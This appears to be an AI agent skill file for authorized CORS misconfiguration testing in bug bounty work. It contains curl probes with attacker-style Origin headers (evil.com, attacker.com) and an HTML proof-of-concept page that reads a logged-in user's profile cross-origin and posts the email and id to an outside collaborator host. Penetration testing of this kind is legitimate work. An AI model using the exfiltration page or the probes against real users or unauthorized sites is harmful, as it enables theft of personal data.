---
name: cors
description: "Invoke this skill when the task is testing for Cross-Origin Resource Sharing misconfiguration vulnerabilities on an authorized target: overly permissive ACAO headers, null-origin trust, subdomain wildcard trust, credential forwarding on wildcard or reflected origins, and pre-flight bypass. Proves real-world impact via authenticated cross-origin data reads. Bug bounty and authorized engagement use only."
---

# CORS Misconfiguration Testing

Under an **authorized** engagement, find CORS policies that allow an attacker-controlled origin to read authenticated API responses, then prove the data that is accessible. The standing finding quality gates apply: a CORS misconfiguration is only a finding once the impacted response contains data with real attacker value (a session token, PII, CSRF token, or sensitive application data).

## Boundaries

| Allowed | Prohibited |
|---|---|
| Sending cross-origin requests with your own test account's session and reading the response | Using a confirmed CORS bypass to read another real user's data |
| Demonstrating what data fields an attacker origin can read from your own authenticated session | Exfiltrating bulk data beyond the minimum fields needed to prove impact |
| Testing null-origin bypass using a sandboxed iframe in your own browser | Hosting a CORS exploit page that targets real users |

## Phase 1: CORS policy enumeration

For every API endpoint discovered by api-recon:

```bash
# Test a single endpoint with a cross-origin request
curl -sI "https://api.target.example.com/v1/user/me" \
  -H "Origin: https://attacker.com" \
  -H "Cookie: session=<your-test-session>"

# Check both ACAO and ACAC headers in response
# Access-Control-Allow-Origin: https://attacker.com  → reflected origin (finding)
# Access-Control-Allow-Credentials: true             → credentials forwarded (critical if reflected)
```

Endpoints to prioritize:
- [ ] `/api/user`, `/api/me`, `/api/profile` — user PII
- [ ] `/api/account`, `/api/settings` — account details, email, phone
- [ ] `/api/payments`, `/api/billing` — payment info
- [ ] `/api/keys`, `/api/tokens` — API keys, access tokens
- [ ] Any endpoint returning a CSRF token in the response body
- [ ] Admin endpoints

## Phase 2: misconfiguration patterns

Test each pattern in order of severity:

### Pattern 1 — Reflected origin with credentials (Critical)

The server reflects any `Origin` back in `ACAO` and sets `ACAC: true`:

```bash
curl -sI "https://api.target.example.com/user" \
  -H "Origin: https://evil.com" \
  -H "Cookie: session=<your-session>" \
  | grep -i "access-control"
# Expected misconfigured response:
# Access-Control-Allow-Origin: https://evil.com
# Access-Control-Allow-Credentials: true
```

### Pattern 2 — Null origin with credentials (High)

```bash
curl -sI "https://api.target.example.com/user" \
  -H "Origin: null" \
  -H "Cookie: session=<your-session>" \
  | grep -i "access-control"
# Misconfigured: Access-Control-Allow-Origin: null + ACAC: true
```

Null origin is reachable from sandboxed iframes, `file://` pages, and certain redirects.

### Pattern 3 — Subdomain wildcard trust (High)

```bash
# Test a subdomain the attacker might take over
curl -sI "https://api.target.example.com/user" \
  -H "Origin: https://sub.target.example.com" \
  -H "Cookie: session=<your-session>" \
  | grep -i "access-control"
# If the subdomain is taken over (see subdomain-takeover skill), this becomes critical
```

### Pattern 4 — TLD+ bypass (Medium)

```bash
# Attacker registers targetexample.com (missing dot)
curl -sI "https://api.target.example.com/user" \
  -H "Origin: https://attackertarget.example.com" \
  -H "Cookie: session=<your-session>" \
  | grep -i "access-control"
# or partial match: notexample.com, target.example.com.evil.com
```

### Pattern 5 — Wildcard without credentials (Low / Informational)

```bash
# Access-Control-Allow-Origin: * without ACAC: true
# This is not exploitable for authenticated endpoints — credentials cannot be sent
# Only a finding if the response contains sensitive data accessible without authentication
```

## Phase 3: impact proof

For each confirmed misconfiguration, prove the data accessible via cross-origin read:

```bash
# Simulate what an attacker page would read
# 1. Make the authenticated cross-origin request with your session cookie
curl -s "https://api.target.example.com/user/profile" \
  -H "Origin: https://evil.com" \
  -H "Cookie: session=<your-session>"

# 2. Record what fields are returned: email, phone, address, payment_method, etc.
```

Build a minimal HTML PoC demonstrating the cross-origin read (host on your own collaborator):

```html
<!-- cors-poc.html — host on your collaborator domain -->
<script>
fetch('https://api.target.example.com/user/profile', {
  credentials: 'include'
})
.then(r => r.json())
.then(data => {
  // Send to your collaborator to prove receipt
  fetch('https://your-collab.oast.pro/cors-data', {
    method: 'POST',
    body: JSON.stringify({email: data.email, id: data.id})
  });
});
</script>
```

Load this page in your own browser while logged in as your test account. Record the collaborator receipt as evidence. Mask real values in the finding body.

## Phase 4: pre-flight and simple request bypass

Some CORS policies only restrict pre-flight requests (OPTIONS) but allow simple requests through:

```bash
# Simple request: GET with no custom headers — no pre-flight needed
curl -s "https://api.target.example.com/data" \
  -H "Origin: https://evil.com" \
  -H "Cookie: session=<your-session>"
# If ACAO is returned on a simple GET, the policy applies — no bypass needed

# Check if CORS is only on pre-flight (OPTIONS) but not on actual request
curl -sI -X OPTIONS "https://api.target.example.com/data" \
  -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: GET" \
  | grep -i "access-control"
# vs
curl -sI -X GET "https://api.target.example.com/data" \
  -H "Origin: https://evil.com" \
  | grep -i "access-control"
```

A CORS header present on the actual response (not just the pre-flight) is what matters for exploitability.

## Tools

| Tool | Use | Notes |
|---|---|---|
| curl | Manual CORS probe for all patterns | Always available |
| CORScanner / corsy | Automated CORS misconfiguration scanning | Verify image availability; use after manual mapping |
| interactsh-client | Collaborator for PoC receipt confirmation | `interactsh-client -server oast.pro` |
| nuclei | CORS template scanning | `nuclei -t misconfiguration/cors*` |

## Completion self-check

- [ ] All five misconfiguration patterns were tested on every high-value API endpoint.
- [ ] Both `ACAO` and `ACAC` headers were checked — `ACAO: *` without `ACAC: true` is not critical.
- [ ] Impact was proven by recording the actual response fields accessible via cross-origin read.
- [ ] PoC was run with your own test session only; collaborator receipt is the evidence.
- [ ] Null-origin test was included for every reflected-origin finding.
- [ ] Subdomain trust findings were cross-referenced with subdomain-takeover results.
